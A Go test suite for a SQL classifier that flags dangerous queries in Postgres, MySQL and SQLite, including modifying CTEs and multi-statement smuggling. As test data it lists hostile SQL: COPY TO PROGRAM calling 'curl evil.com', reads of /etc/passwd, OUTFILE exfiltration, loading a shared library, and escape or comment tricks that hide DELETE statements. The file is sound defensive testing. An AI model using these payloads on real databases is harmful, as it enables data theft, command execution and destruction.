package lite_test

import (
	"errors"
	"testing"

	"github.com/dimaggi-ai/tool-guard-core/pkg/sqlguard"
	"github.com/dimaggi-ai/tool-guard-core/pkg/sqlguard/lite"
)

// All three dialects must register.
func TestLite_AllDialectsRegistered(t *testing.T) {
	for _, d := range []string{"postgres", "mysql", "sqlite"} {
		if _, ok := sqlguard.Get(d); !ok {
			t.Errorf("dialect %q not registered", d)
		}
	}
}

// PG: every attack class from the breakage suite must be detected.
func TestLite_Postgres_AttackClasses(t *testing.T) {
	cases := []struct {
		name string
		sql  string
		// At least one of these flags must be set to signal danger to
		// the engine. A pure-SELECT with no flag would slip through
		// any "top_level_kinds: [SELECT] + no_dynamic_sql + no_program_exec"
		// rule.
		check func(c sqlguard.Classification) bool
	}{
		// Statement-shape detection
		{"DROP TABLE", "DROP TABLE users",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"DELETE", "DELETE FROM users",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"UPDATE", "UPDATE users SET email='x'",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"INSERT", "INSERT INTO users VALUES (1)",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"GRANT", "GRANT ALL ON users TO PUBLIC",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"TRUNCATE", "TRUNCATE TABLE users",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"ALTER", "ALTER TABLE users ADD COLUMN x INT",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		{"CREATE TABLE", "CREATE TABLE foo (id INT)",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		// Dynamic SQL primitives
		{"DO block", "DO $$ BEGIN EXECUTE 'DR'||'OP TABLE users'; END $$;",
			func(c sqlguard.Classification) bool { return c.UsesDynamicSQL || !c.IsPureSelect() }},
		{"CALL", "CALL pg_terminate_backend(1)",
			func(c sqlguard.Classification) bool { return c.UsesDynamicSQL || !c.IsPureSelect() }},
		{"PREPARE", "PREPARE p AS DROP TABLE users",
			func(c sqlguard.Classification) bool { return c.UsesDynamicSQL || !c.IsPureSelect() }},
		{"EXECUTE", "EXECUTE p",
			func(c sqlguard.Classification) bool { return c.UsesDynamicSQL || !c.IsPureSelect() }},
		{"CREATE FUNCTION", "CREATE FUNCTION f() RETURNS void AS $$ BEGIN END $$ LANGUAGE plpgsql",
			func(c sqlguard.Classification) bool { return c.UsesDynamicSQL || !c.IsPureSelect() }},
		// Shell-via-DB
		{"COPY FROM PROGRAM", "COPY users FROM PROGRAM 'whoami'",
			func(c sqlguard.Classification) bool { return c.UsesProgram }},
		{"COPY TO PROGRAM", "COPY users TO PROGRAM 'curl evil.com'",
			func(c sqlguard.Classification) bool { return c.UsesProgram }},
		// LOAD
		{"LOAD shared lib", "LOAD '/tmp/evil.so'",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		// SET ROLE
		{"SET ROLE", "SET ROLE postgres",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
		// Modifying CTE — the proof point
		{"WITH d AS (DELETE...) SELECT", "WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d",
			func(c sqlguard.Classification) bool { return c.MutatesViaCTE }},
		{"WITH u AS (UPDATE...) SELECT", "WITH u AS (UPDATE users SET email='x' RETURNING id) SELECT * FROM u",
			func(c sqlguard.Classification) bool { return c.MutatesViaCTE }},
		{"WITH i AS (INSERT...) SELECT", "WITH i AS (INSERT INTO users VALUES (1,'evil') RETURNING id) SELECT * FROM i",
			func(c sqlguard.Classification) bool { return c.MutatesViaCTE }},
		// Multi-statement
		{"multi-stmt", "SELECT 1; DROP TABLE users",
			func(c sqlguard.Classification) bool { return c.StmtCount > 1 || !c.IsPureSelect() }},
		// EXPLAIN — not a SELECT
		{"EXPLAIN ANALYZE DELETE", "EXPLAIN ANALYZE DELETE FROM users",
			func(c sqlguard.Classification) bool { return !c.IsPureSelect() }},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			cl, err := sqlguard.Classify("postgres", c.sql)
			if err != nil {
				t.Fatalf("parse: %v", err)
			}
			if !c.check(cl) {
				t.Errorf("attack %q classified as benign: %+v", c.sql, cl)
			}
		})
	}
}

// Clean SELECTs must remain allowed.
func TestLite_Postgres_CleanSelects(t *testing.T) {
	cases := []string{
		"SELECT 1",
		"SELECT id, email FROM users",
		"SELECT count(*) FROM payments",
		"SELECT u.id, p.amount FROM users u JOIN payments p ON p.user_id = u.id",
		"WITH q AS (SELECT 1) SELECT * FROM q",
		"WITH RECURSIVE r AS (SELECT 1 UNION SELECT n+1 FROM r WHERE n < 10) SELECT * FROM r",
	}
	for _, sql := range cases {
		t.Run(sql, func(t *testing.T) {
			cl, _ := sqlguard.Classify("postgres", sql)
			if !cl.IsPureSelect() {
				t.Errorf("clean SELECT classified as non-pure: %q → %+v", sql, cl)
			}
			if cl.MutatesViaCTE {
				t.Errorf("clean SELECT flagged as MutatesViaCTE: %q", sql)
			}
		})
	}
}

// Function-call collection.
func TestLite_Postgres_DangerousFunctions(t *testing.T) {
	cases := map[string]string{
		"SELECT pg_read_file('/etc/passwd')":                       "pg_read_file",
		"SELECT pg_terminate_backend(1)":                           "pg_terminate_backend",
		"SELECT pg_read_binary_file('/etc/passwd')":                "pg_read_binary_file",
		"SELECT lo_import('/etc/passwd')":                          "lo_import",
		"SELECT * FROM dblink('host=evil','SELECT 1') AS t(c int)": "dblink",
	}
	for sql, want := range cases {
		t.Run(want, func(t *testing.T) {
			cl, _ := sqlguard.Classify("postgres", sql)
			found := false
			for _, fn := range cl.Functions {
				if fn == want {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("function %q not collected from %q (got %v)", want, sql, cl.Functions)
			}
		})
	}
}

// MySQL attack classes.
func TestLite_MySQL_AttackClasses(t *testing.T) {
	cases := []struct {
		name string
		sql  string
		bad  bool
	}{
		{"DROP TABLE", "DROP TABLE users", true},
		{"DELETE", "DELETE FROM users", true},
		{"REPLACE", "REPLACE INTO users VALUES (1,'a')", true},
		{"LOAD DATA INFILE", "LOAD DATA INFILE '/etc/passwd' INTO TABLE users", true},
		{"SELECT INTO OUTFILE", "SELECT * INTO OUTFILE '/tmp/exfil' FROM users", true},
		{"SELECT load_file", "SELECT load_file('/etc/passwd')", true},
		{"clean SELECT", "SELECT id FROM users", false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			cl, _ := sqlguard.Classify("mysql", c.sql)
			// "bad" = some flag should be set OR not pure SELECT
			bad := !cl.IsPureSelect() || cl.UsesProgram || cl.UsesDynamicSQL
			if bad != c.bad {
				t.Errorf("got bad=%v want %v for %q: %+v", bad, c.bad, c.sql, cl)
			}
		})
	}
}

// WITH ... <DML> — the post-CTE keyword is the real top-level.
// Pre-fix, lite classified these as SELECT because WITH was in the
// SELECT keyword set; KeywordPastWith now walks past the CTE.
func TestLite_Postgres_WithThenDML_NotSelect(t *testing.T) {
	cases := []string{
		"WITH x AS (SELECT 1) DELETE FROM users",
		"WITH x AS (SELECT 1) UPDATE users SET email='x'",
		"WITH x AS (SELECT 1) INSERT INTO users VALUES (99,'evil')",
		"WITH x AS (SELECT 1) MERGE INTO users USING src ON users.id=src.id WHEN MATCHED THEN DELETE",
		"WITH a AS (SELECT 1), b AS (SELECT 2) DELETE FROM users WHERE id < 100",
		"WITH RECURSIVE r AS (SELECT 1 UNION SELECT n+1 FROM r WHERE n < 10) DELETE FROM logs",
		"WITH x AS NOT MATERIALIZED (SELECT 1) UPDATE users SET email='x'",
	}
	for _, sql := range cases {
		t.Run(sql[:min(50, len(sql))], func(t *testing.T) {
			cl, err := sqlguard.Classify("postgres", sql)
			if err != nil {
				t.Fatalf("parse: %v", err)
			}
			if cl.IsPureSelect() {
				t.Errorf("WITH+DML classified as pure SELECT: %q → %+v", sql, cl)
			}
		})
	}
	// Sanity: WITH+SELECT (the legit case) still classifies as SELECT.
	cl, _ := sqlguard.Classify("postgres", "WITH x AS (SELECT 1) SELECT * FROM x")
	if !cl.IsPureSelect() {
		t.Errorf("WITH+SELECT overblocked")
	}
}

// Dollar-quote tag scan must reject dots. Pre-fix, $a.b$ was
// accepted as an opener (because the tag scan used isIdentCont which
// allows '.'), letting an attacker bleed content past PG's actual
// tag parser into the policy decision.
func TestLite_Postgres_DollarQuoteTagRestricted(t *testing.T) {
	// $$valid$$ — empty-tag dollar string
	if cl, err := sqlguard.Classify("postgres", "SELECT $$ inside $$"); err != nil || !cl.IsPureSelect() {
		t.Errorf("empty-tag dollar-string broke: err=%v cl=%+v", err, cl)
	}
	// $valid_tag$body$valid_tag$ — alphanumeric tag works
	if cl, err := sqlguard.Classify("postgres", "SELECT $tag$ body $tag$"); err != nil || !cl.IsPureSelect() {
		t.Errorf("alphanumeric-tag broke: err=%v cl=%+v", err, cl)
	}
	// $a.b$ ... ; ... $a.b$ — the bypass attempt. Pre-fix, the
	// tokenizer accepted `$a.b$` as a single-span dollar-quote
	// opener-and-closer (because `.` was in isIdentCont), masking
	// the embedded `;` from SplitTopLevelStatements and the second
	// statement INSERT INTO logs. Post-fix, `.` is not a valid tag
	// char; the strip leaves the `;` visible so multi-statement
	// detection fires, IsPureSelect is false.
	cl, _ := sqlguard.Classify("postgres", "SELECT 1 $a.b$ ; INSERT INTO logs VALUES (1) $a.b$ ;")
	if cl.IsPureSelect() {
		t.Errorf("dollar-quote-with-dot bypass: classified as pure SELECT: %+v", cl)
	}
}

// Table extraction — closes `TABLE pg_authid` + information_schema
// probes. Catches the SELECT-shorthand bypass.
func TestLite_Postgres_TableExtraction(t *testing.T) {
	cases := []struct {
		sql    string
		expect []string
	}{
		{"SELECT * FROM users", []string{"users"}},
		{"SELECT * FROM pg_catalog.pg_authid", []string{"pg_catalog.pg_authid"}},
		{"TABLE pg_authid", []string{"pg_authid"}},
		{"SELECT u.id, p.amount FROM users u JOIN payments p ON p.user_id = u.id", []string{"users", "payments"}},
		{"SELECT * FROM information_schema.tables", []string{"information_schema.tables"}},
		{"INSERT INTO logs VALUES (1)", []string{"logs"}},
		{"UPDATE users SET email='x'", []string{"users"}},
		{"DELETE FROM users", []string{"users"}},
		// CTE names are not real tables — must be excluded.
		{"WITH q AS (SELECT 1) SELECT * FROM q", nil},
		{"WITH a AS (SELECT * FROM users) SELECT * FROM a", []string{"users"}},
	}
	for _, c := range cases {
		cl, _ := sqlguard.Classify("postgres", c.sql)
		// Compare as sets.
		got := map[string]struct{}{}
		for _, t := range cl.Tables {
			got[t] = struct{}{}
		}
		for _, want := range c.expect {
			if _, ok := got[want]; !ok {
				t.Errorf("%q: missing table %q (got %v)", c.sql, want, cl.Tables)
			}
		}
	}
}

// SQLite attack classes.
func TestLite_SQLite_AttackClasses(t *testing.T) {
	cases := []struct {
		name string
		sql  string
		bad  bool
	}{
		{"DROP TABLE", "DROP TABLE users", true},
		{"DELETE", "DELETE FROM users", true},
		{"ATTACH DATABASE", "ATTACH DATABASE '/etc/passwd' AS x", true},
		{"PRAGMA writable_schema", "PRAGMA writable_schema = ON", true},
		{"clean SELECT", "SELECT id FROM users", false},
		{"WITH cte SELECT", "WITH q AS (SELECT 1) SELECT * FROM q", false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			cl, _ := sqlguard.Classify("sqlite", c.sql)
			bad := !cl.IsPureSelect() || cl.UsesProgram || cl.UsesDynamicSQL || cl.MutatesViaCTE
			if bad != c.bad {
				t.Errorf("got bad=%v want %v for %q: %+v", bad, c.bad, c.sql, cl)
			}
		})
	}
}

// --- C2 regression suite ---

func TestLite_QuotedIdentifiersPreserved(t *testing.T) {
	t.Run("postgres quoted function", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `SELECT "pg_read_file"('/etc/passwd')`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Functions, "pg_read_file")
	})

	t.Run("postgres schema-qualified quoted function", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `SELECT "pg_catalog"."pg_read_file"('/etc/passwd')`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Functions, "pg_read_file")
		assertContains(t, cl.FunctionsQualified, "pg_catalog.pg_read_file")
	})

	t.Run("postgres quoted table", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `SELECT * FROM "pg_authid"`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Tables, "pg_authid")
	})

	t.Run("postgres schema-qualified quoted table", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `SELECT * FROM "pg_catalog"."pg_authid"`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Tables, "pg_catalog.pg_authid")
	})

	t.Run("postgres TABLE shorthand quoted", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `TABLE "pg_authid"`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Tables, "pg_authid")
	})

	t.Run("postgres comma-join hidden table", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `SELECT * FROM users u, "pg_authid" p WHERE u.id = 1`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Tables, "users")
		assertContains(t, cl.Tables, "pg_authid")
	})

	t.Run("mysql backtick table and function", func(t *testing.T) {
		cl, err := sqlguard.Classify("mysql", "SELECT `load_file`('/etc/passwd') FROM `mysql`.`user`")
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Functions, "load_file")
		assertContains(t, cl.Tables, "mysql.user")
		if !cl.UsesProgram || cl.ReadOnly {
			t.Errorf("expected UsesProgram=true, ReadOnly=false, got %+v", cl)
		}
	})

	t.Run("sqlite bracket and double-quoted table", func(t *testing.T) {
		for _, sql := range []string{
			`SELECT * FROM [sqlite_master]`,
			`SELECT * FROM "sqlite_master"`,
		} {
			cl, err := sqlguard.Classify("sqlite", sql)
			if err != nil {
				t.Fatalf("parse %q: %v", sql, err)
			}
			assertContains(t, cl.Tables, "sqlite_master")
		}
	})

	t.Run("quoted CTE name before DML", func(t *testing.T) {
		cases := []struct {
			dialect string
			sql     string
			want    sqlguard.Kind
		}{
			{"postgres", `WITH "x" AS (SELECT 1) DELETE FROM "users"`, sqlguard.KindDelete},
			{"postgres", `WITH "select" AS (SELECT 1) DELETE FROM "users"`, sqlguard.KindDelete},
			{"mysql", "WITH `x` AS (SELECT 1) DELETE FROM `users`", sqlguard.KindDelete},
			{"sqlite", `WITH [x] AS (SELECT 1) DELETE FROM [users]`, sqlguard.KindDelete},
			{"sqlite", `WITH "x" AS (SELECT 1) UPDATE "users" SET a = 1`, sqlguard.KindUpdate},
		}
		for _, tc := range cases {
			cl, err := sqlguard.Classify(tc.dialect, tc.sql)
			if err != nil {
				t.Fatalf("%s %q: unexpected error: %v", tc.dialect, tc.sql, err)
			}
			if cl.IsPureSelect() || cl.ReadOnly {
				t.Errorf("%s %q: classified as pure SELECT/ReadOnly: %+v", tc.dialect, tc.sql, cl)
			}
			if len(cl.TopLevelKinds) != 1 || cl.TopLevelKinds[0] != tc.want {
				t.Errorf("%s %q: got kinds %v, want [%s]", tc.dialect, tc.sql, cl.TopLevelKinds, tc.want)
			}
			assertContains(t, cl.Tables, "users")
		}
	})
}

func TestLite_EscapeStringAndQuoteBypasses(t *testing.T) {
	t.Run("postgres E-string backslash escape smuggling", func(t *testing.T) {
		cases := []string{
			`SELECT E'\''; DELETE FROM users -- '`,
			`SELECT e'\''; DELETE FROM users -- '`,
			`SELECT E'\\'; DELETE FROM users -- '`,
			`SELECT E'\\\''; DELETE FROM users -- '`,
			`SELECT 'C:\'; DELETE FROM users -- '`,
		}
		for _, sql := range cases {
			cl, err := sqlguard.Classify("postgres", sql)
			if err != nil {
				t.Fatalf("%q: unexpected error: %v", sql, err)
			}
			if cl.StmtCount != 2 || cl.IsPureSelect() || cl.ReadOnly {
				t.Errorf("BYPASS on %q: expected 2 stmts (SELECT, DELETE), got %+v", sql, cl)
			}
			if len(cl.TopLevelKinds) != 2 || cl.TopLevelKinds[1] != sqlguard.KindDelete {
				t.Errorf("BYPASS on %q: got kinds %v, want [SELECT DELETE]", sql, cl.TopLevelKinds)
			}
		}
	})

	t.Run("mysql backslash string smuggling", func(t *testing.T) {
		cases := []string{
			`SELECT '\''; DELETE FROM users -- '`,
			`SELECT '\\'; DELETE FROM users -- '`,
			`SELECT "\""; DELETE FROM users -- "`,
			`SELECT "a\"; DELETE FROM users -- "`,
			`SELECT 1--1; DELETE FROM users`,
		}
		for _, sql := range cases {
			cl, err := sqlguard.Classify("mysql", sql)
			if err != nil {
				t.Fatalf("%q: unexpected error: %v", sql, err)
			}
			if cl.StmtCount != 2 || cl.IsPureSelect() || cl.ReadOnly {
				t.Errorf("BYPASS on %q: expected 2 stmts (SELECT, DELETE), got %+v", sql, cl)
			}
			if len(cl.TopLevelKinds) != 2 || cl.TopLevelKinds[1] != sqlguard.KindDelete {
				t.Errorf("BYPASS on %q: got kinds %v, want [SELECT DELETE]", sql, cl.TopLevelKinds)
			}
		}
	})

	t.Run("mysql version-specific executable comments", func(t *testing.T) {
		multiCases := []string{
			`SELECT 1 /*!50000 ; DELETE FROM users */`,
			`SELECT 1 /*! ; DROP TABLE users */`,
			`SELECT 1 /*M!100500 ; DELETE FROM users */`,
			`SELECT /* non-nested /* comment */ ; DELETE FROM users /* */`,
		}
		for _, sql := range multiCases {
			cl, err := sqlguard.Classify("mysql", sql)
			if err != nil {
				t.Fatalf("%q: unexpected error: %v", sql, err)
			}
			if cl.StmtCount < 2 || cl.IsPureSelect() || cl.ReadOnly {
				t.Errorf("BYPASS on %q: expected multi-stmt non-SELECT, got %+v", sql, cl)
			}
		}

		cl, err := sqlguard.Classify("mysql", `SELECT /*!50000 load_file('/etc/passwd') */`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Functions, "load_file")
		if !cl.UsesProgram || cl.ReadOnly {
			t.Errorf("executable comment load_file not flagged: %+v", cl)
		}

		cl, err = sqlguard.Classify("mysql", `SELECT * FROM /*!50000 mysql.user */`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		assertContains(t, cl.Tables, "mysql.user")
	})

	t.Run("postgres SELECT INTO newtable is mutation", func(t *testing.T) {
		cl, err := sqlguard.Classify("postgres", `SELECT * INTO newtable FROM users`)
		if err != nil {
			t.Fatalf("parse: %v", err)
		}
		if cl.IsPureSelect() || cl.ReadOnly {
			t.Errorf("SELECT INTO classified as pure SELECT/ReadOnly: %+v", cl)
		}
		assertContains(t, cl.Tables, "newtable")
		assertContains(t, cl.Tables, "users")
	})
}

// SELECT ... INTO creates a table wherever the SELECT stands.
func TestLite_SelectIntoCreatesATable(t *testing.T) {
	for sql, want := range map[string]sqlguard.Kind{
		"SELECT * INTO t FROM a":                                           "CREATE",
		"WITH a AS (SELECT 1) (SELECT 1 AS x INTO t)":                      "CREATE",
		"WITH a AS (SELECT 1) ((SELECT 1 AS x INTO t) UNION SELECT 2)":     "CREATE",
		"WITH a AS (SELECT 1) (SELECT insert INTO t FROM b)":               "CREATE",
		"WITH a AS (SELECT 1) (SELECT (1) insert INTO t)":                  "CREATE",
		"WITH a AS (SELECT 1) (SELECT x.as INTO t FROM b AS x)":            "CREATE",
		"WITH a AS (INSERT INTO t SELECT 1 RETURNING *) SELECT 1":          "SELECT",
		"WITH a AS (WITH b AS (SELECT 1) INSERT INTO t SELECT 1) SELECT 1": "SELECT",
	} {
		cl, err := sqlguard.Classify("postgres", sql)
		if err != nil {
			t.Errorf("%q: %v", sql, err)
			continue
		}
		if len(cl.TopLevelKinds) != 1 || cl.TopLevelKinds[0] != want || cl.ReadOnly {
			t.Errorf("%q: got %+v, want one %s statement that is not read-only", sql, cl, want)
		}
	}
}

func TestLite_WithCTEResolutionAllDialects(t *testing.T) {
	// Multi-CTE and single-CTE followed by DML across postgres, mysql, sqlite.
	for _, dialect := range []string{"postgres", "mysql", "sqlite"} {
		cases := []struct {
			sql  string
			want sqlguard.Kind
		}{
			{"WITH x AS (SELECT 1) DELETE FROM users", sqlguard.KindDelete},
			{"WITH x AS (SELECT 1) UPDATE users SET name='pwn'", sqlguard.KindUpdate},
			{"WITH x AS (SELECT 1) INSERT INTO users VALUES (1)", sqlguard.KindInsert},
			{"WITH a AS (SELECT 1), b AS (SELECT 2) DELETE FROM users", sqlguard.KindDelete},
			{"WITH a(x) AS (SELECT 1), b(y) AS (SELECT 2) UPDATE users SET name='pwn'", sqlguard.KindUpdate},
		}
		for _, tc := range cases {
			t.Run(dialect+"/"+tc.sql, func(t *testing.T) {
				cl, err := sqlguard.Classify(dialect, tc.sql)
				if err != nil {
					t.Fatalf("parse: %v", err)
				}
				if cl.IsPureSelect() || cl.ReadOnly {
					t.Errorf("BYPASS: %+v", cl)
				}
				if len(cl.TopLevelKinds) != 1 || cl.TopLevelKinds[0] != tc.want {
					t.Errorf("got kinds %v, want [%s]", cl.TopLevelKinds, tc.want)
				}
			})
		}

		// Malformed WITH must fail closed (return non-nil error), never KindSelect!
		malformed := []string{
			"WITH",
			"WITH x AS (SELECT 1)",
			"WITH x AS (SELECT 1),",
			"WITH x AS (SELECT 1 DELETE FROM users",
			"WITH x (SELECT 1) DELETE FROM users",
			"WITH AS (SELECT 1) SELECT 1",
		}
		for _, sql := range malformed {
			t.Run(dialect+"/malformed/"+sql, func(t *testing.T) {
				cl, err := sqlguard.Classify(dialect, sql)
				if err == nil {
					t.Errorf("malformed WITH %q succeeded instead of failing closed: %+v", sql, cl)
				}
			})
		}

		// Modifying CTE must set MutatesViaCTE=true and ReadOnly=false.
		t.Run(dialect+"/modifying_cte", func(t *testing.T) {
			cl, err := sqlguard.Classify(dialect, "WITH x AS (DELETE FROM users RETURNING *) SELECT * FROM x")
			if err != nil {
				t.Fatalf("parse: %v", err)
			}
			if !cl.MutatesViaCTE || cl.ReadOnly {
				t.Errorf("expected MutatesViaCTE=true, ReadOnly=false; got %+v", cl)
			}
		})
	}
}

// A CTE can have its own WITH clause before the word that writes.
func TestLite_ModifyingCTEBehindAnotherWith(t *testing.T) {
	for _, sql := range []string{
		"WITH a AS (WITH b AS (SELECT 1) DELETE FROM users RETURNING i) SELECT * FROM a",
		"WITH a AS (WITH b AS (SELECT 1), c (i) AS (SELECT 2) UPDATE users SET i = 1 RETURNING i) SELECT * FROM a",
		"WITH a AS (WITH b AS (SELECT 1) (INSERT INTO users VALUES (1) RETURNING i)) SELECT * FROM a",
		"WITH a AS ((WITH b AS NOT MATERIALIZED (SELECT 1) DELETE FROM users RETURNING i)) SELECT * FROM a",
		"WITH RECURSIVE a (i) AS (WITH b AS (SELECT 1 AS i) SEARCH DEPTH FIRST BY i SET o DELETE FROM users RETURNING i) SELECT * FROM a",
		"WITH a AS (WITH b AS (WITH c AS (SELECT 1) SELECT * FROM c) MERGE INTO users USING b ON true WHEN MATCHED THEN DELETE RETURNING 1) SELECT * FROM a",
	} {
		cl, err := sqlguard.Classify("postgres", sql)
		if err != nil {
			t.Errorf("%q: %v", sql, err)
			continue
		}
		if !cl.MutatesViaCTE || cl.ReadOnly {
			t.Errorf("BYPASS: %q: %+v", sql, cl)
		}
		if !lite.HasModifyingCTE(sql) {
			t.Errorf("HasModifyingCTE(%q) = false", sql)
		}
	}
	for _, sql := range []string{
		"WITH a AS (WITH b AS (SELECT 1) SELECT * FROM b) SELECT * FROM a",
		"SELECT * FROM (WITH b AS (SELECT 1 AS i) SELECT * FROM b) x FOR UPDATE",
		"SELECT * FROM (SELECT * FROM f() AS (i int) FOR UPDATE) x",
	} {
		cl, err := sqlguard.Classify("postgres", sql)
		if err != nil || cl.MutatesViaCTE || !cl.IsPureSelect() {
			t.Errorf("%q: %+v, %v, want a plain SELECT", sql, cl, err)
		}
	}
	// Here the main statement writes, and no CTE does.
	if sql := "WITH b AS (SELECT 1) DELETE FROM users"; lite.HasModifyingCTE(sql) {
		t.Errorf("HasModifyingCTE(%q) = true", sql)
	}
}

func TestLite_UnclosedConstructsFailClosed(t *testing.T) {
	cases := []struct {
		dialect string
		sql     string
	}{
		{"postgres", "SELECT 'unclosed"},
		{"postgres", `SELECT E'unclosed\'`},
		{"postgres", `SELECT "unclosed`},
		{"postgres", `SELECT "a""`},
		{"postgres", "SELECT /* unclosed"},
		{"postgres", "SELECT /* nested /* unclosed */"},
		{"postgres", "SELECT $$ unclosed"},
		{"postgres", "SELECT $tag$ unclosed"},
		{"mysql", "SELECT 'unclosed"},
		{"mysql", `SELECT 'unclosed\'`},
		{"mysql", `SELECT "unclosed`},
		{"mysql", `SELECT "unclosed\"`},
		{"mysql", "SELECT `unclosed"},
		{"mysql", "SELECT `a``"},
		{"mysql", "SELECT /* unclosed"},
		{"mysql", "SELECT 1 /*!50000 ; DELETE FROM users"},
		{"sqlite", "SELECT 'unclosed"},
		{"sqlite", `SELECT "unclosed`},
		{"sqlite", "SELECT [unclosed"},
		{"sqlite", "SELECT /* unclosed"},
	}
	for _, tc := range cases {
		t.Run(tc.dialect+"/"+tc.sql, func(t *testing.T) {
			cl, err := sqlguard.Classify(tc.dialect, tc.sql)
			if err == nil {
				t.Errorf("unclosed construct %q (%s) did not fail closed: %+v", tc.sql, tc.dialect, cl)
			}
		})
	}
}

func TestLite_BenignQueriesNoFalsePositives(t *testing.T) {
	cases := []struct {
		dialect    string
		sql        string
		wantTables []string
	}{
		{"postgres", "SELECT 'it''s;fine' FROM users", []string{"users"}},
		{"postgres", `SELECT E'hello \'world\'' FROM users`, []string{"users"}},
		{"postgres", `SELECT E'hello ''world''' FROM users`, []string{"users"}},
		{"postgres", `SELECT "a;b", "a""b" FROM users`, []string{"users"}},
		{"postgres", `SELECT EXTRACT(YEAR FROM created_at) FROM users`, []string{"users"}},
		{"postgres", "WITH a(id) AS (SELECT id FROM users), b(id) AS (SELECT id FROM payments) SELECT * FROM a JOIN b ON a.id = b.id", []string{"users", "payments"}},
		{"postgres", "SELECT $1 + $2 FROM users", []string{"users"}},
		{"mysql", `SELECT 'it\'s;fine' FROM users`, []string{"users"}},
		{"mysql", `SELECT 'it''s;fine' FROM users`, []string{"users"}},
		{"mysql", `SELECT "hello \"world\"" FROM users`, []string{"users"}},
		{"mysql", "SELECT /*+ MAX_EXECUTION_TIME(1000) */ id FROM `users`", []string{"users"}},
		{"mysql", "SELECT `a;b`, `a``b` FROM `users`", []string{"users"}},
		{"mysql", "SELECT id FROM users # trailing comment ; DROP TABLE users", []string{"users"}},
		{"mysql", "WITH a AS (SELECT 1), b AS (SELECT 2) SELECT * FROM a JOIN b ON 1=1", nil},
		{"sqlite", "SELECT 'it''s;fine' FROM users", []string{"users"}},
		{"sqlite", `SELECT "a;b" FROM [users]`, []string{"users"}},
		{"sqlite", "WITH a AS (SELECT id FROM users), b AS (SELECT id FROM orders) SELECT * FROM a, b", []string{"users", "orders"}},
	}
	for _, tc := range cases {
		t.Run(tc.dialect+"/"+tc.sql[:min(45, len(tc.sql))], func(t *testing.T) {
			cl, err := sqlguard.Classify(tc.dialect, tc.sql)
			if err != nil {
				t.Fatalf("benign query failed: %v", err)
			}
			if !cl.IsPureSelect() || !cl.ReadOnly || cl.MutatesViaCTE || cl.UsesProgram || cl.UsesDynamicSQL {
				t.Errorf("benign query overblocked: %+v", cl)
			}
			for _, wt := range tc.wantTables {
				assertContains(t, cl.Tables, wt)
			}
			if tc.wantTables == nil && len(cl.Tables) != 0 {
				t.Errorf("expected no tables (CTEs only), got %v", cl.Tables)
			}
		})
	}
}

func assertContains(t *testing.T, slice []string, want string) {
	t.Helper()
	for _, s := range slice {
		if s == want {
			return
		}
	}
	t.Errorf("missing %q in %v", want, slice)
}

func TestLite_ExportedHelpers(t *testing.T) {
	pgQ := lite.DialectQuirks{DollarQuotes: true, DoubleQuoteIdentifiers: true}
	mysqlQ := lite.DialectQuirks{BacktickIdentifiers: true, DoubleQuoteIdentifiers: true}

	// UnclosedConstructError returned for unclosed quotes/comments.
	for _, tc := range []struct {
		sql string
		q   lite.DialectQuirks
	}{
		{`SELECT "unclosed`, pgQ},
		{"SELECT `unclosed", mysqlQ},
		{`SELECT 1 /*!50000 ; DELETE FROM u`, mysqlQ},
		{`SELECT E'unclosed\'`, pgQ},
	} {
		_, err := lite.StripCommentsAndStrings(tc.sql, tc.q)
		var ue lite.UnclosedConstructError
		if !errors.As(err, &ue) {
			t.Errorf("StripCommentsAndStrings(%q): expected UnclosedConstructError, got %v", tc.sql, err)
		}
	}

	// Quoted identifier with semicolon does not split statements.
	stripped, err := lite.StripCommentsAndStrings(`SELECT "a;b" FROM "pg_authid"`, pgQ)
	if err != nil {
		t.Fatalf("strip: %v", err)
	}
	parts := lite.SplitTopLevelStatements(stripped)
	if len(parts) != 1 {
		t.Errorf("expected 1 statement, got %d: %v", len(parts), parts)
	}
	assertContains(t, lite.CollectTables(stripped), "pg_authid")

	// Quoted function preserved through StripCommentsAndStrings + CollectFunctions.
	strippedFn, err := lite.StripCommentsAndStrings(`SELECT "pg_read_file"('/etc/passwd')`, pgQ)
	if err != nil {
		t.Fatalf("strip: %v", err)
	}
	assertContains(t, lite.CollectFunctions(strippedFn), "pg_read_file")

	// Multi-CTE with quoted names resolved by KeywordPastWith.
	if kw := lite.KeywordPastWith(`WITH "a" AS (SELECT 1), "b" AS (SELECT 2) DELETE FROM users`); kw != "DELETE" {
		t.Errorf("KeywordPastWith multi-CTE = %q, want DELETE", kw)
	}
}
